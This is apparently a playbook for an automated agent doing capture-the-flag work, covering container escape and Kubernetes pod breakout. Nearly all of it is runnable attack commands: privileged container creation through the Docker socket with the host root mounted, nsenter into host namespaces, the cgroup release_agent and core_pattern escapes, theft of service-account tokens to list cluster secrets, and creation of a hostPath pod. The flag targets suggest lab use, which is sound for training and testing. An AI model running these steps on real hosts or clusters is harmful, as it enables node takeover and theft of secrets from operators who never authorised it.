---
id: intranet/container-escape
title: Container Escape & Kubernetes Pod Breakout
domain: intranet
tags: [container, docker, escape, kubernetes, k8s, privileged, cap_sys_admin, cgroup, hostpath, nsenter, serviceaccount]
triggers: [docker, container, escape, privileged, k8s, kubernetes, pod, host, socket, cgroup, mount, namespace]
summary: Detect container breakout vectors (docker.sock, privileged caps, host mounts, cgroup release_agent) and escalate to the host/node.
---
# Container Escape & Kubernetes Pod Breakout

## 1. Assess Container Posture
```bash
id
cat /proc/1/cgroup
cat /proc/self/status | rg 'CapEff|Seccomp|NoNewPrivs'
capsh --print 2>/dev/null || cat /proc/self/status | rg Cap
ls -la /.dockerenv /run/.containerenv /var/run/docker.sock /run/containerd/containerd.sock 2>/dev/null
mount | head -n 30
ls -la /var/run/secrets/kubernetes.io/serviceaccount 2>/dev/null
```
- `CapEff` decoded: check `CAP_SYS_ADMIN`, `CAP_SYS_PTRACE`, `CAP_NET_ADMIN`, `CAP_DAC_READ_SEARCH`.
- `Seccomp: 0` means seccomp disabled (more escape paths); `NoNewPrivs: 0` allows setuid/setcap.
- Check for mounted host paths (`/host`, `/mnt/host`, `/var/lib/docker`, `/proc` with host PID namespace).

## 2. Docker Socket / Runtime API
- If `/var/run/docker.sock` exists (or TCP 2375/2376):
```bash
curl --unix-socket /var/run/docker.sock http://localhost/version
curl --unix-socket /var/run/docker.sock http://localhost/containers/json
# create privileged container with host root mounted
curl --unix-socket /var/run/docker.sock -X POST -H 'Content-Type: application/json' \
  -d '{"Image":"alpine","Cmd":["sh","-c","cat /host/flag*"],"HostConfig":{"Binds":["/:/host"],"Privileged":true}}' \
  http://localhost/containers/create?name=pwn
curl --unix-socket /var/run/docker.sock -X POST http://localhost/containers/pwn/start
curl --unix-socket /var/run/docker.sock http://localhost/containers/pwn/logs?stdout=1
```
- If `docker` CLI exists, simpler: `docker run --rm -v /:/host alpine cat /host/flag*`.
- containerd socket: `ctr` may not exist; use `nerdctl`/API if available.

## 3. Privileged Container / Host Namespaces
- If `CAP_SYS_ADMIN` or privileged:
```bash
mkdir -p /tmp/host && mount --bind / /tmp/host 2>/dev/null
# or mount host root device:
cat /proc/partitions; mount /dev/sda1 /mnt 2>/dev/null; ls /mnt
```
- `nsenter` into host namespaces if host PID visible (`ls /proc | rg '^1$'` and `ps -ef` shows host processes):
```bash
nsenter -t 1 -m -u -i -n -p -- sh -c 'id; cat /flag* 2>/dev/null'
```
- `/proc/1/root` often points to host root when PID namespace shared: `ls /proc/1/root/; cat /proc/1/root/flag*`.
- `release_agent` escape (cgroup v1, CAP_SYS_ADMIN):
```bash
mkdir /tmp/cgrp && mount -t cgroup -o rdma cgroup /tmp/cgrp && mkdir /tmp/cgrp/x
echo 1 > /tmp/cgrp/x/notify_on_release
host_path=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "$host_path/cmd" > /tmp/cgrp/release_agent
echo '#!/bin/sh' > /cmd; echo 'cat /flag > /tmp/out' >> /cmd; chmod +x /cmd
echo $$ > /tmp/cgrp/x/cgroup.procs
cat /tmp/out
```
- `core_pattern` escape if `/proc/sys/kernel/core_pattern` writable: `|/bin/sh -c ...`.

## 4. Kubernetes ServiceAccount Abuse
```bash
SA=/var/run/secrets/kubernetes.io/serviceaccount
cat $SA/token | cut -d. -f2 | base64 -d 2>/dev/null; echo
APISERVER=https://kubernetes.default.svc
curl -sk --cacert $SA/ca.crt -H "Authorization: Bearer $(cat $SA/token)" $APISERVER/api/v1/namespaces
curl -sk --cacert $SA/ca.crt -H "Authorization: Bearer $(cat $SA/token)" $APISERVER/api/v1/namespaces/*/secrets
```
- Check RBAC: `curl ... /apis/authorization.k8s.io/v1/selfsubjectrulesreviews -X POST -d '{"spec":{"namespace":"default"}}'`.
- List secrets/pods/deployments; read secrets for flags/creds; create privileged pod with hostPath `/` if allowed:
```bash
curl -sk --cacert $SA/ca.crt -H "Authorization: Bearer $(cat $SA/token)" -H 'Content-Type: application/json' \
  -X POST $APISERVER/api/v1/namespaces/default/pods -d '{"apiVersion":"v1","kind":"Pod","metadata":{"name":"pwn"},"spec":{"containers":[{"name":"c","image":"alpine","command":["sh","-c","cat /host/flag*"],"volumeMounts":[{"name":"h","mountPath":"/host"}]}],"volumes":[{"name":"h","hostPath":{"path":"/"}}]}}'
```
- Kubelet API (10250) with SA token or anonymous: `/pods`, `/run/<ns>/<pod>/<container>` (exec/read files).
- Check node name (`echo $NODE_NAME`), cloud metadata for node IAM creds (see `cloud/aws-attack`).

## 5. Flag Extraction
- After host access: `cat /host/flag* /flag* /root/flag* 2>/dev/null`; check `/var/lib/kubelet`, `/var/lib/docker/volumes`, node env.
- Record escape vector, target host, and command in `facts.jsonl`.

## Pitfalls
- Host mounts may be read-only; check `mount` options and remount if CAP_SYS_ADMIN.
- Creating K8s pods requires RBAC; if forbidden, read secrets/configmaps first.
- Avoid crashing host/kubelet; prefer read-only host file access.
